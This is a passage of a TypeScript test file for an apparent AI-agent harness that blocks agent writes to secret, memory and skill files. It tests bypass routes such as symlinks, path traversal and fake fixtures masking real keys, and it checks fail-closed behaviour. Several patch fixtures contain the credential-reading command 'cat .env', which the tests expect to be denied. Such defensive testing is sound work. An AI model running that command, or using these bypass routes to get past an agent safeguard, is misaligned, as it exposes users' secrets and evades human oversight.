      const filePath = "/repo/packages/core/test/credential-guard.test.ts";
      expect(containsRawSecret(REALISTIC_ASSIGNED_KEY)).toBe(true);

      const hit = classifyLocalWriteGuard("Write", {
        file_path: filePath,
        content: REALISTIC_ASSIGNED_KEY
      }, bindingConfig, {
        cwd: "/repo",
        repositoryRoot: "/repo",
        toolPathResolutions: [{ originalPath: filePath, resolvedPath: filePath }]
      });
      expect(hit?.category).toBe("secret-write-guard");
    });

    it("does not let an obvious-fake example hide a separate realistic credential", () => {
      const filePath = "/repo/packages/core/test/credential-guard.test.ts";
      const hit = classifyLocalWriteGuard("Write", {
        file_path: filePath,
        content: [FAKE_ASSIGNED_KEY, REALISTIC_ASSIGNED_KEY].join("\n")
      }, bindingConfig, {
        cwd: "/repo",
        repositoryRoot: "/repo",
        toolPathResolutions: [{ originalPath: filePath, resolvedPath: filePath }]
      });
      expect(hit?.category).toBe("secret-write-guard");
    });

    it.each([
      {
        label: "same-token",
        content: ["OPENAI_API_KEY", `${FAKE_CREDENTIAL_VALUE}${REALISTIC_CREDENTIAL_VALUE}`].join("=")
      },
      {
        label: "connection-query",
        content: [
          "DATABASE_URL=postgres://fixture:",
          FAKE_CREDENTIAL_VALUE,
          "@localhost/db?api_key=",
          REALISTIC_CREDENTIAL_VALUE
        ].join("")
      },
      {
        label: "pem-mixed-body",
        content: [
          ["-----BEGIN", "PRIVATE", "KEY-----"].join(" "),
          FAKE_CREDENTIAL_VALUE,
          ["MIIEvQIBADAN", "BgkqhkiG9w0BAQEFAASCBKcwggSjAgEA"].join(""),
          ["-----END", "PRIVATE", "KEY-----"].join(" ")
        ].join("\n")
      }
    ])("does not let an exact fake fixture hide realistic residue in a $label wrapper", ({ content }) => {
      const filePath = "/repo/packages/core/test/credential-guard.test.ts";
      expect(containsRawSecret(content)).toBe(true);

      const hit = classifyLocalWriteGuard("Write", {
        file_path: filePath,
        content
      }, bindingConfig, {
        cwd: "/repo",
        repositoryRoot: "/repo",
        toolPathResolutions: [{ originalPath: filePath, resolvedPath: filePath }]
      });
      expect(hit?.category).toBe("secret-write-guard");
    });

    it("anchors approved roots to the canonical repository root, not a nested invocation cwd", () => {
      const nestedCwd = "/repo/packages/core/src";
      const nestedLookalike = "test/credential-guard.test.ts";
      const trueFixture = "../test/credential-guard.test.ts";

      expect(classifyLocalWriteGuard("Write", {
        file_path: nestedLookalike,
        content: FAKE_ASSIGNED_KEY
      }, bindingConfig, {
        cwd: nestedCwd,
        repositoryRoot: "/repo",
        toolPathResolutions: [{
          originalPath: nestedLookalike,
          resolvedPath: "/repo/packages/core/src/test/credential-guard.test.ts"
        }]
      })?.category).toBe("secret-write-guard");

      expect(classifyLocalWriteGuard("Write", {
        file_path: trueFixture,
        content: FAKE_ASSIGNED_KEY
      }, bindingConfig, {
        cwd: nestedCwd,
        repositoryRoot: "/repo",
        toolPathResolutions: [{
          originalPath: trueFixture,
          resolvedPath: "/repo/packages/core/test/credential-guard.test.ts"
        }]
      })).toBeUndefined();
    });

    it("fails closed when canonical repository-root evidence is absent", () => {
      const filePath = "/repo/packages/core/test/credential-guard.test.ts";
      const hit = classifyLocalWriteGuard("Write", {
        file_path: filePath,
        content: FAKE_ASSIGNED_KEY
      }, bindingConfig, {
        cwd: "/repo",
        toolPathResolutions: [{ originalPath: filePath, resolvedPath: filePath }]
      });
      expect(hit?.category).toBe("secret-write-guard");
    });

    it.each([
      undefined,
      [],
      [{ originalPath: "/repo/packages/core/test/credential-guard.test.ts", error: "symlink-cycle" }]
    ])("fails closed without usable canonical path evidence: %o", (toolPathResolutions) => {
      const filePath = "/repo/packages/core/test/credential-guard.test.ts";
      const hit = classifyLocalWriteGuard("Write", {
        file_path: filePath,
        content: FAKE_ASSIGNED_KEY
      }, bindingConfig, {
        cwd: "/repo",
        repositoryRoot: "/repo",
        toolPathResolutions
      });
      expect(hit?.category).toBe("secret-write-guard");
    });

    it("allows a fixture example when another patch target has clean content", () => {
      const approvedPath = "packages/core/test/credential-guard.test.ts";
      const ordinaryPath = "packages/core/src/config.ts";
      const patch = [
        "*** Begin Patch",
        `*** Update File: ${approvedPath}`,
        "@@",
        `+${FAKE_ASSIGNED_KEY}`,
        `*** Update File: ${ordinaryPath}`,
        "@@",
        "+export const enabled = true;",
        "*** End Patch"
      ].join("\n");

      const hit = classifyLocalWriteGuard("apply_patch", { patch }, bindingConfig, {
        cwd: "/repo",
        repositoryRoot: "/repo",
        toolPathResolutions: [
          { originalPath: approvedPath, resolvedPath: `/repo/${approvedPath}` },
          { originalPath: ordinaryPath, resolvedPath: `/repo/${ordinaryPath}` }
        ]
      });
      expect(hit).toBeUndefined();
      const decision = classifyHarnessPreTool(createDemoDataset(), baseInput({
        toolName: "apply_patch",
        toolInput: { patch },
        cwd: "/repo",
        repositoryRoot: "/repo",
        toolPathResolutions: [
          { originalPath: approvedPath, resolvedPath: `/repo/${approvedPath}` },
          { originalPath: ordinaryPath, resolvedPath: `/repo/${ordinaryPath}` }
        ]
      }), bindingConfig);
      expect(decision.permission).toBe("allow");
    });

    it("keeps credential inspection for another file in a patch with an approved fixture", () => {
      const approvedPath = "packages/core/test/credential-guard.test.ts";
      const ordinaryPath = "packages/core/src/config.ts";
      const patch = [
        "*** Begin Patch",
        `*** Update File: ${approvedPath}`,
        "@@",
        `+${FAKE_ASSIGNED_KEY}`,
        `*** Update File: ${ordinaryPath}`,
        "@@",
        "+cat .env",
        "*** End Patch"
      ].join("\n");
      const input = baseInput({
        toolName: "apply_patch",
        toolInput: { patch },
        cwd: "/repo",
        repositoryRoot: "/repo",
        toolPathResolutions: [
          { originalPath: approvedPath, resolvedPath: `/repo/${approvedPath}` },
          { originalPath: ordinaryPath, resolvedPath: `/repo/${ordinaryPath}` }
        ]
      });

      expect(classifyLocalWriteGuard("apply_patch", { patch }, bindingConfig, input)).toBeUndefined();
      const decision = classifyHarnessPreTool(createDemoDataset(), input, bindingConfig);
      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("local-inspection-block");
      expect(decision.event?.metadata?.inspectionCredentialExposure).toBe(true);
    });

    it.each([
      ["fixture content", (approvedPath: string) => [
        `*** Update File: ${approvedPath}`,
        "@@",
        `+${FAKE_ASSIGNED_KEY}`,
        "+cat .env"
      ]],
      ["patch preamble", (approvedPath: string) => [
        "+cat .env",
        `*** Update File: ${approvedPath}`,
        "@@",
        `+${FAKE_ASSIGNED_KEY}`
      ]]
    ] as const)("keeps credential inspection for %s beside a fixture value", (_location, lines) => {
      const approvedPath = "packages/core/test/credential-guard.test.ts";
      const patch = ["*** Begin Patch", ...lines(approvedPath), "*** End Patch"].join("\n");
      const decision = classifyHarnessPreTool(createDemoDataset(), baseInput({
        toolName: "apply_patch",
        toolInput: { patch },
        cwd: "/repo",
        repositoryRoot: "/repo",
        toolPathResolutions: [{ originalPath: approvedPath, resolvedPath: `/repo/${approvedPath}` }]
      }), bindingConfig);

      expect(decision.permission).toBe("deny");
      expect(decision.event?.metadata?.inspectionCredentialExposure).toBe(true);
    });

    it("attributes a credential to the file containing it in a mixed patch", () => {
      const cleanPath = "packages/core/test/clean.test.ts";
      const secretPath = "packages/core/src/config.ts";
      const patch = [
        "*** Begin Patch",
        `*** Update File: ${cleanPath}`,
        "@@",
        "+export const enabled = true;",
        `*** Update File: ${secretPath}`,
        "@@",
        `+${REALISTIC_ASSIGNED_KEY}`,
        "*** End Patch"
      ].join("\n");
      const hit = classifyLocalWriteGuard("apply_patch", { patch }, bindingConfig);
      expect(hit?.category).toBe("secret-write-guard");
      expect(hit?.reason).not.toContain(secretPath);
      expect(hit?.reason).not.toContain(cleanPath);
    });

    it("does not extend a fixture exception to the same fake value in source", () => {
      const approvedPath = "packages/core/test/credential-guard.test.ts";
      const ordinaryPath = "packages/core/src/config.ts";
      const patch = [
        "*** Begin Patch",
        `*** Update File: ${approvedPath}`,
        "@@",
        `+${FAKE_ASSIGNED_KEY}`,
        `*** Update File: ${ordinaryPath}`,
        "@@",
        `+${FAKE_ASSIGNED_KEY}`,
        "*** End Patch"
      ].join("\n");
      const hit = classifyLocalWriteGuard("apply_patch", { patch }, bindingConfig, {
        cwd: "/repo",
        repositoryRoot: "/repo",
        toolPathResolutions: [
          { originalPath: approvedPath, resolvedPath: `/repo/${approvedPath}` },
          { originalPath: ordinaryPath, resolvedPath: `/repo/${ordinaryPath}` }
        ]
      });
      expect(hit?.category).toBe("secret-write-guard");
      expect(hit?.reason).not.toContain(ordinaryPath);
      expect(hit?.reason).not.toContain(approvedPath);
    });

    it("inspects and unions divergent sentinel-bearing apply_patch carriers", () => {
      const approvedPath = "packages/core/test/credential-guard.test.ts";
      const ordinaryPath = "packages/core/src/config.ts";
      const approvedPatch = [
        "*** Begin Patch",
        `*** Update File: ${approvedPath}`,
        "@@",
        `+${FAKE_ASSIGNED_KEY}`,
        "*** End Patch"
      ].join("\n");
      const divergentPatch = [
        "*** Begin Patch",
        `*** Update File: ${ordinaryPath}`,
        "@@",
        `+${REALISTIC_ASSIGNED_KEY}`,
        "*** End Patch"
      ].join("\n");
      const toolInput = { patch: approvedPatch, command: divergentPatch };

      expect(extractToolFilePaths(toolInput)).toEqual([approvedPath, ordinaryPath]);
      const hit = classifyLocalWriteGuard("apply_patch", toolInput, bindingConfig, {
        cwd: "/repo",
        repositoryRoot: "/repo",
        toolPathResolutions: [
          { originalPath: approvedPath, resolvedPath: `/repo/${approvedPath}` },
          { originalPath: ordinaryPath, resolvedPath: `/repo/${ordinaryPath}` }
        ]
      });
      expect(hit?.category).toBe("secret-write-guard");
      expect(hit?.reason).not.toContain(ordinaryPath);
    });
  });

  it("keeps the local-write cap above every tracked source file in this repo", () => {
    expect(LOCAL_WRITE_SECRET_SCAN_MAX_CHARS).toBeGreaterThanOrEqual(1024 * 1024);
  });

  // A symlink is a complete bypass without realpath: the alias looks like ordinary source.
  describe("symlink aliases", () => {
    it.each([
      ["memory root", "/repo/notes/today.md", "/Users/u/.serai/projects/repo/memory/facts/current.md", "memory-write-guard"],
      ["secret file", "/repo/notes/config.txt", "/Users/u/project/.env", "secret-write-guard"]
    ])("guards a %s reached through a symlinked path", (_label, originalPath, resolvedPath, category) => {
      expect(classifyLocalWriteGuard("Write", { file_path: originalPath })).toBeUndefined();

      const hit = classifyLocalWriteGuard("Write", { file_path: originalPath }, defaultHarnessEnforcementConfig, {
        cwd: "/repo",
        toolPathResolutions: [{ originalPath, resolvedPath }]
      });
      expect(hit?.category).toBe(category);
      expect(hit?.reason).not.toContain(originalPath);
      expect(hit?.reason).not.toContain(resolvedPath);
    });

    it("resolves a relative realpath against the invocation root", () => {
      const hit = classifyLocalWriteGuard("Write", { file_path: "notes/today.md" }, defaultHarnessEnforcementConfig, {
        cwd: "/repo",
        toolPathResolutions: [{ originalPath: "notes/today.md", resolvedPath: ".claude/memory/facts/current.md" }]
      });
      expect(hit?.category).toBe("memory-write-guard");
    });

    it("leaves an ordinary resolved path alone", () => {
      expect(classifyLocalWriteGuard("Write", { file_path: "/repo/src/a.ts" }, defaultHarnessEnforcementConfig, {
        cwd: "/repo",
        toolPathResolutions: [{ originalPath: "/repo/src/a.ts", resolvedPath: "/repo/packages/core/src/a.ts" }]
      })).toBeUndefined();
    });

    it("denies traversal that starts in native recall but resolves outside every allowed root", () => {
      const originalPath = "/Users/u/.claude/memory/../../../../tmp/out.txt";
      const hit = classifyLocalWriteGuard("Write", { file_path: originalPath }, defaultHarnessEnforcementConfig, {
        cwd: "/repo",
        toolPathResolutions: [{ originalPath, resolvedPath: "/tmp/out.txt" }]
      });

      expect(hit?.category).toBe("memory-write-guard");
      expect(hit?.reason).not.toContain(originalPath);
      expect(hit?.reason).not.toContain("/tmp/out.txt");
    });

    it("denies a native recall symlink whose canonical target is an ordinary outside path", () => {
      const originalPath = "/Users/u/.claude/memory/link.md";
      const hit = classifyLocalWriteGuard("Write", { file_path: originalPath }, defaultHarnessEnforcementConfig, {
        cwd: "/repo",
        toolPathResolutions: [{ originalPath, resolvedPath: "/tmp/out.txt" }]
      });

      expect(hit?.category).toBe("memory-write-guard");
      expect(hit?.reason).not.toContain(originalPath);
      expect(hit?.reason).not.toContain("/tmp/out.txt");
    });

    it("denies a native recall exemption when canonical resolution fails", () => {
      const originalPath = "/Users/u/.codex/memories/MEMORY.md";
      const hit = classifyLocalWriteGuard("Write", { file_path: originalPath }, defaultHarnessEnforcementConfig, {
        cwd: "/repo",
        toolPathResolutions: [{ originalPath, error: "symlink-cycle" }]
      });

      expect(hit?.category).toBe("memory-write-guard");
      expect(hit?.reason).toMatch(/^Serai blocked a write because durable memory must be governed\./);
      expect(hit?.reason).not.toContain(originalPath);
      expect(hit?.reason).not.toContain("symlink-cycle");
    });

    it("accepts traversal that canonically re-enters an allowed native recall root", () => {
      const originalPath = "/Users/u/apps/web/../../.claude/memory/facts/current.md";
      expect(classifyLocalWriteGuard("Write", { file_path: originalPath }, defaultHarnessEnforcementConfig, {
        cwd: "/repo",
        toolPathResolutions: [{
          originalPath,
          resolvedPath: "/Users/u/.claude/memory/facts/current.md"
        }]
      })).toBeUndefined();
    });

    it("accepts an ordinary alias whose canonical target is allowed native recall", () => {
      const originalPath = "/repo/notes/native-memory.md";
      expect(classifyLocalWriteGuard("Write", { file_path: originalPath }, defaultHarnessEnforcementConfig, {
        cwd: "/repo",
        toolPathResolutions: [{
          originalPath,
          resolvedPath: "/Users/u/.hermes/memory/session.md"
        }]
      })).toBeUndefined();
    });

    it("guards a symlinked memory root through the real PreToolUse entry point", () => {
      const dataset = createDemoDataset();
      const decision = classifyHarnessPreTool(dataset, {
        workspaceId: "ws_demo",
        projectId: "proj_serai",
        actorId: "agent_codex",
        surface: "codex",
        eventName: "PreToolUse",
        toolName: "Write",
        toolInput: { file_path: "/repo/notes/today.md", content: "fixture" },
        cwd: "/repo",
        toolPathResolutions: [{
          originalPath: "/repo/notes/today.md",
          resolvedPath: "/Users/u/.serai/projects/repo/memory/facts/current.md"
        }]
      }, bindingConfig);

      expect(decision).toMatchObject({ permission: "deny", category: "memory-write-guard" });
    });
  });

  it.each(["MultiEdit", "NotebookEdit"])("guards write-shaped tool %s", (tool) => {
    expect(classifyLocalWriteGuard(tool, { file_path: "/x/.env" })?.category).toBe("secret-write-guard");
  });

  it.each(["Write", "Edit", "file.write"])("guards write-shaped skill tool %s", (tool) => {
    expect(
      classifyLocalWriteGuard(tool, { file_path: "/Users/u/.claude/skills/release/SKILL.md" }, skillBindingConfig)?.category
    ).toBe("skill-write-guard");
  });

  it.each(["Read", "Bash", "Grep", "Glob"])("never guards non-write tool %s", (tool) => {
    expect(classifyLocalWriteGuard(tool, { file_path: "/x/.env" })).toBeUndefined();
  });

  it.each(["Read", "Bash"])("never guards a skill path for non-write tool %s", (tool) => {
    expect(classifyLocalWriteGuard(tool, { file_path: "/Users/u/.agents/skills/release/SKILL.md" }, skillBindingConfig)).toBeUndefined();
  });

  it("returns undefined for an ordinary source write", () => {
    expect(classifyLocalWriteGuard("Write", { file_path: "/repo/src/index.ts" })).toBeUndefined();
  });

  it("respects config toggles", () => {
    expect(
      classifyLocalWriteGuard("Write", { file_path: "/x/.env" }, { ...defaultHarnessEnforcementConfig, guardSecretWrites: false })
    ).toBeUndefined();
    expect(
      classifyLocalWriteGuard("Write", { file_path: "/x/MEMORY.md" }, { ...defaultHarnessEnforcementConfig, guardMemoryWrites: false })
    ).toBeUndefined();
    expect(
      classifyLocalWriteGuard("Write", { file_path: "/Users/u/.agents/skills/release/SKILL.md" }, {
        ...defaultHarnessEnforcementConfig,
        guardSkillWrites: false
      })
    ).toBeUndefined();
  });
});

// ---------------------------------------------------------------------
// Tool-name helpers
// ---------------------------------------------------------------------
describe("tool-name helpers", () => {
  it.each(["mcp__serai__hub_invoke_tool", "hub.get_context", "hub_record_memory", "hub"])(
    "isSeraiHubTool true for %s",
    (name) => expect(isSeraiHubTool(name)).toBe(true)
  );
  it.each(["mcp__github__push_branch", "Write", "github.push_branch"])(
    "isSeraiHubTool false for %s",
    (name) => expect(isSeraiHubTool(name)).toBe(false)
  );

  it.each(["Read", "Bash", "exec_command", "functions.exec_command", "Write", "Edit", "apply_patch", "ApplyPatch", "file.write", "shell.bash", "fs.read", "functions.update_goal"])(
    "isAgentNativeLocalTool true for %s",
    (name) => expect(isAgentNativeLocalTool(name)).toBe(true)
  );
  it.each(["image_gen.imagegen", "image_gen__imagegen", "imagegen"])(
    "recognizes the host image generator %s as native",
    (name) => expect(isAgentNativeLocalTool(name)).toBe(true)
  );
  it.each(["image_gen.delete", "image_gen__upload", "other.imagegen"])(
    "does not promote unrelated image tool %s",
    (name) => expect(isAgentNativeLocalTool(name)).toBe(false)
  );
  it.each(["github.push_branch", "mcp__github__push_branch", "hub.get_context", "someconnector.write", "local.write", "process.bash"])(
    "isAgentNativeLocalTool false for %s",
    (name) => expect(isAgentNativeLocalTool(name)).toBe(false)
  );

  it.each(["mcp__github__push_branch", "mcp__slack__post_message", "mem0.search_memories", "mem0.get_memories"])(
    "isLikelyExternalConnectorCall true for %s",
    (name) => expect(isLikelyExternalConnectorCall(name)).toBe(true)
  );
  it.each(["mcp__serai__hub_invoke_tool", "mcp__node_repl__js", "Bash", "github.push_branch"])(
    "isLikelyExternalConnectorCall false for %s",
    (name) => expect(isLikelyExternalConnectorCall(name)).toBe(false)
  );

  // G035 (triage-0821): the hub's always-on bootstrap verbs have no catalog row by construction.
  // Exact names only, in every transport spelling — never a `hub_*` prefix rule.
  it.each([
    "mcp__serai__hub_session_start",
    "hub_session_start",
    "hub.session_start",
    "MCP__SERAI__HUB_LOAD_TOOLS",
    "hub_load_tools",
    "hub.load_tools",
    "  hub_session_start  "
  ])("isSeraiHubBootstrapTool true for %s", (name) => expect(isSeraiHubBootstrapTool(name)).toBe(true));

  it.each([
    "hub_invoke_tool",
    "hub_record_memory",
    "hub_enable_connector",
    "hub_session_start_extra",
    "hub_load_tools_now",
    "mcp__serai__not_registered",
    "mcp__github__push_branch",
    "hub",
    "",
    "Bash"
  ])("isSeraiHubBootstrapTool false for %s", (name) => expect(isSeraiHubBootstrapTool(name)).toBe(false));

  it.each([
    ["mcp__github__push_branch", "github.push_branch"],
    ["mcp__slack__post_message", "slack.post_message"],
    ["github.push_branch", "github.push_branch"],
    ["ApplyPatch", "apply_patch"],
    ["Write", "Write"]
  ])("normalizeHarnessToolName(%s) = %s", (input, expected) => {
    expect(normalizeHarnessToolName(input)).toBe(expected);
  });

  it.each([
    "apply_patch",
    "ApplyPatch",
    "applypatch",
    "functions.apply_patch",
    "functions__apply_patch",
    "functions:apply_patch"
  ])("classifies unregistered native patch spelling %s as write risk", (toolName) => {
    expect(fallbackHarnessToolRiskLevel(toolName)).toBe("write");
  });

  it.each(["Read", "unknown.tool", "mcp__github__push_branch", "mcp__node_repl__js"])("keeps non-write fallback %s at read risk", (toolName) => {
    expect(fallbackHarnessToolRiskLevel(toolName)).toBe("read");
  });
});

// ---------------------------------------------------------------------
// quickClassifyHarnessPreTool (dataset-free)
// ---------------------------------------------------------------------
describe("quickClassifyHarnessPreTool", () => {
  it("resolves a secret write to deny without touching the dataset", () => {
    const result = quickClassifyHarnessPreTool("Write", { file_path: "/x/.env" });
    expect(result.kind).toBe("resolved");
    if (result.kind !== "resolved") throw new Error("expected resolved");
    expect(result.decision.permission).toBe("deny");
    expect(result.decision.category).toBe("secret-write-guard");
    expect(result.decision.persist).toBe(true);
  });

  it("resolves a hub-owned skill write to deny without touching the dataset", () => {
    const result = quickClassifyHarnessPreTool("file.write", { file_path: "/Users/u/.codex/skills/release/SKILL.md" }, skillBindingConfig);
    expect(result.kind).toBe("resolved");
    if (result.kind !== "resolved") throw new Error("expected resolved");
    expect(result.decision.permission).toBe("deny");
    expect(result.decision.category).toBe("skill-write-guard");
    expect(result.decision.requiredAction).toBe("use_hub_skill");
  });

  it("allows a skill write when skill-write guarding is disabled in the config", () => {
    const result = quickClassifyHarnessPreTool("Write", { file_path: "/Users/u/.agents/skills/release/SKILL.md" });
    expect(result).toMatchObject({ kind: "resolved", decision: { permission: "allow", category: "local-allow" } });
  });

  it("resolves only the governed Serai invocation transport to allow without the dataset", () => {
    const result = quickClassifyHarnessPreTool("mcp__serai__hub_invoke_tool", {});
    expect(result).toMatchObject({ kind: "resolved", decision: { permission: "allow", persist: false } });
  });

  it.each(["hub_enable_connector", "mcp__serai__not_registered"])(
    "does not trust hub-shaped tool %s by prefix alone",
    (tool) => {
      expect(quickClassifyHarnessPreTool(tool, {})).toEqual({
        kind: "needs-dataset",
        normalizedToolName: normalizeHarnessToolName(tool)
      });
    }
  );

  // G035 (triage-0821): hub_session_start / hub_load_tools have no catalog row BY DESIGN — they
  // are how an agent reaches the catalog at all. Before this allowlist they fell to the dataset
  // pass, missed, and came back as `route_tool_through_hub`: route the hub bootstrap through the
  // hub the agent had not been allowed to bootstrap. A remediation that cannot be followed.
  it.each([
    "mcp__serai__hub_session_start",
    "hub_session_start",
    "mcp__serai__hub_load_tools",
    "hub_load_tools"
  ])("resolves the hub bootstrap tool %s to allow without the dataset", (tool) => {
    const result = quickClassifyHarnessPreTool(tool, {});
    expect(result).toMatchObject({
      kind: "resolved",
      decision: { permission: "allow", category: "local-allow", persist: false }
    });
    if (result.kind !== "resolved") throw new Error("expected resolved");
    expect(result.decision.requiredAction).toBeUndefined();
    expect(result.decision.reason).toMatch(/bootstrap/i);
  });

  it.each(["hub_find_tools", "mcp__serai__hub_find_tools", "hub.get_tool_schema", "mcp__serai__hub_get_tool_schema"])(
    "allows read-only hub discovery %s without catalog hydration",
    (tool) => {
      expect(quickClassifyHarnessPreTool(tool, {})).toMatchObject({
        kind: "resolved",
        decision: { permission: "allow", category: "local-allow" }
      });
    }
  );
  it.each(["hub_call", "mcp__serai__hub_call", "hub_create_hub_token", "mcp__serai__hub_create_hub_token"])(
    "keeps dispatch and mutation verb %s behind catalog resolution",
    (tool) => expect(quickClassifyHarnessPreTool(tool, {})).toMatchObject({ kind: "needs-dataset" })
  );

  it.each(["hub_search_external_memory", "mcp__serai__hub_search_external_memory", "hub.search_external_memory"])(
    "allows the exact governed mem0 read %s without recursive hub steering",
    (toolName) => {
      const decision = classifyHarnessPreTool(createDemoDataset(), baseInput({ toolName, toolInput: { actorId: "agent_codex", query: "preference" } }), bindingConfig);
      expect(decision).toMatchObject({ permission: "allow", category: "local-allow", persist: false });
      expect(decision.requiredAction).toBeUndefined();
    }
  );
  it("keeps an unknown hub memory verb behind catalog resolution", () => {
    expect(quickClassifyHarnessPreTool("mcp__serai__hub_delete_external_memory", {})).toMatchObject({ kind: "needs-dataset" });
  });

  it.each(["image_gen.imagegen", "image_gen__imagegen", "imagegen"])(
    "receipts host image generation %s without a hub rewrite",
    (toolName) => {
      const decision = classifyHarnessPreTool(createDemoDataset(), baseInput({ toolName, toolInput: { prompt: "A mountain" } }), bindingConfig);
      expect(decision).toMatchObject({ permission: "allow", category: "local-allow", persist: true });
      expect(decision.requiredAction).toBeUndefined();
      expect(decision.governedRewrite).toBeUndefined();
      expect(decision.receipt).toBeDefined();
    }
  );

  it("keeps a full classify of the hub bootstrap out of the recursive route-through-hub remediation", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "mcp__serai__hub_session_start", toolInput: {} }),
      bindingConfig
    );
    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
    expect(decision.requiredAction).not.toBe("route_tool_through_hub");
    expect(decision.reason).not.toMatch(/not a recognized agent-native or hub-catalog tool/);
  });

  it("still fails closed on a near-miss bootstrap name that is not on the allowlist", () => {
    expect(quickClassifyHarnessPreTool("hub_session_start_v2", {})).toEqual({
      kind: "needs-dataset",
      normalizedToolName: normalizeHarnessToolName("hub_session_start_v2")
    });
  });

  it("asks before a direct external connector call when hub routing is required", () => {
    const args = { repo: "avenox/serai", branch: "main", nested: { keep: [1, true, null] } };
    const result = quickClassifyHarnessPreTool("mcp__github__push_branch", args);
    if (result.kind !== "resolved") throw new Error("expected resolved");
    expect(result.decision.permission).toBe("ask");
    expect(result.decision.category).toBe("ungoverned-external");
    expect(result.decision.requiredAction).toBe("route_tool_through_hub");
    expect(result.decision.governedRewrite).toEqual({
      tool: "hub_invoke_tool",
      input: { toolName: "mcp__github__push_branch", toolInput: args },
      confidence: "name-unresolved"
    });
    const rewriteInput = result.decision.governedRewrite?.input;
    expect(rewriteInput && "toolInput" in rewriteInput && rewriteInput.toolInput).toBe(args);
  });

  it("allows a direct external connector call when hub routing is disabled", () => {
    const result = quickClassifyHarnessPreTool("mcp__github__push_branch", {}, {
      ...defaultHarnessEnforcementConfig,
      requireHubForExternalTools: false
    });
    expect(result).toMatchObject({ kind: "resolved", decision: { permission: "allow" } });
    if (result.kind !== "resolved") throw new Error("expected resolved");
    expect(result.decision.governedRewrite).toBeUndefined();
  });

  it.each(["Read", "Bash", "Grep", "Glob", "Edit", "apply_patch", "ApplyPatch"])("allows agent-native tool %s (fail open)", (tool) => {
    const result = quickClassifyHarnessPreTool(tool, { file_path: "/repo/src/x.ts" });
    expect(result).toMatchObject({ kind: "resolved", decision: { permission: "allow", category: "local-allow" } });
  });

  it.each(["update_goal", "functions.update_goal", "update_plan", "get_goal", "functions.apply_patch"])(
    "allows Codex meta-control tool %s without hub dataset hydration",
    (tool) => {
      const result = quickClassifyHarnessPreTool(tool, {});
      expect(result).toMatchObject({ kind: "resolved", decision: { permission: "allow", category: "local-allow" } });
    }
  );

  it("defers a dotted catalog-looking name to the full dataset pass", () => {
    const result = quickClassifyHarnessPreTool("github.push_branch", {});
    expect(result).toEqual({ kind: "needs-dataset", normalizedToolName: "github.push_branch" });
  });

  // Hermes/OpenClaw namespace their built-in primitives. These must resolve like the
  // bare primitive (fail open / guard), NOT be treated as unknown tools.
  it.each(["file.write", "fs.read", "shell.bash", "terminal.bash", "text_editor.edit", "file__write", "file:write"])(
    "allows a namespaced runtime primitive %s on a normal path (fail open like the bare tool)",
    (tool) => {
      const result = quickClassifyHarnessPreTool(tool, { file_path: "/repo/src/x.ts" });
      expect(result).toMatchObject({ kind: "resolved", decision: { permission: "allow", category: "local-allow" } });
    }
  );

  it("still guards a namespaced runtime write to a secret path (file.write -> .env)", () => {
    const result = quickClassifyHarnessPreTool("file.write", { file_path: "/x/.env" });
    if (result.kind !== "resolved") throw new Error("expected resolved");
    expect(result.decision.permission).toBe("deny");
    expect(result.decision.category).toBe("secret-write-guard");
  });

  it("does NOT strip a non-native namespace — github.push_branch still defers to the dataset", () => {
    // `github` is not a native namespace, so the suffix `push_branch` is never mistaken
    // for a local primitive; it stays a possibly-governed catalog tool.
    expect(quickClassifyHarnessPreTool("github.push_branch", {})).toEqual({
      kind: "needs-dataset",
      normalizedToolName: "github.push_branch"
    });
  });

  it.each(["local.write", "process.bash"])(
    "does NOT trust generic native-looking prefix %s as an agent primitive",
    (tool) => {
      expect(quickClassifyHarnessPreTool(tool, { file_path: "/repo/src/x.ts" })).toEqual({
        kind: "needs-dataset",
        normalizedToolName: tool
      });
    }
  );
});

describe("stripNativeNamespace", () => {
  it.each([
    ["file.write", "write"],
    ["fs.read", "read"],
    ["shell.bash", "bash"],
    ["text_editor.str_replace", "str_replace"],
    ["file__write", "write"],
    ["terminal:bash", "bash"]
  ])("strips the known native namespace from %s", (input, expected) => {
    expect(stripNativeNamespace(input)).toBe(expected);
  });

  it.each(["github.push_branch", "slack.post_message", "write", "someconnector.write", "local.write", "process.bash"])(
    "leaves %s untouched (head is not a curated native namespace)",
    (input) => expect(stripNativeNamespace(input)).toBe(input)
  );
});

// ---------------------------------------------------------------------
// harnessUnreachableDecision (dogfood-recon R5 — fail closed, not open)
// ---------------------------------------------------------------------
describe("harnessUnreachableDecision", () => {
  it("denies a possibly-governed tool when the hub cannot be reached", () => {
    const decision = harnessUnreachableDecision("github.push_branch");
    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("hub-unreachable");
    expect(decision.persist).toBe(false);
    expect(decision.reason).toContain("github.push_branch");
    expect(decision.reason).toMatch(/hub doctor/);
  });

  it("never fails open — the Layer-1 invariant this change exists to hold", () => {
    // A regression to permission:"allow" here is exactly the hub-blip bypass R5 closes.
    expect(harnessUnreachableDecision("anything").permission).not.toBe("allow");
    // `ask` would be non-binding on Codex (advisory, exit 0), so it must be a hard deny.
    expect(harnessUnreachableDecision("anything").permission).toBe("deny");
  });

  it("renders as a binding block on both surfaces (deny, not advisory)", () => {
    const decision = harnessUnreachableDecision("github.push_branch");
    // Codex: deny -> exit code 2 (the harness honours it); ask would be exit 0.
    expect(renderCodexPreTool(decision).exitCode).toBe(2);
    // Claude Code: non-empty JSON carrying a deny permissionDecision.
    const cc = renderClaudeCodePreTool(decision);
    expect(cc.stdout).toContain("\"deny\"");
  });

  it("falls back to a generic noun when the tool name is empty", () => {
    expect(harnessUnreachableDecision("").reason).toContain("\"tool\"");
  });
});

// ---------------------------------------------------------------------
// classifyHarnessPreTool (full, dataset-backed)
// ---------------------------------------------------------------------
describe("classifyHarnessPreTool", () => {
  beforeEach(() => {
    vi.useFakeTimers();
    // Align with the demo approval fixture's valid window (matches harness.test.ts).
    vi.setSystemTime(new Date("2026-05-17T12:00:00.000Z"));
  });
  afterEach(() => {
    vi.useRealTimers();
  });

  it("binds a hub-default-gated catalog tool by default (no user preset)", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({ toolName: "github.push_branch" }));
    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("governed-needs-approval");
    expect(decision.persist).toBe(true);
    expect(decision.evaluation?.decision).toBe("needs_approval");
  });

  it("records no per-call Coach offer on a memory write guard", () => {
    const dataset = createDemoDataset();
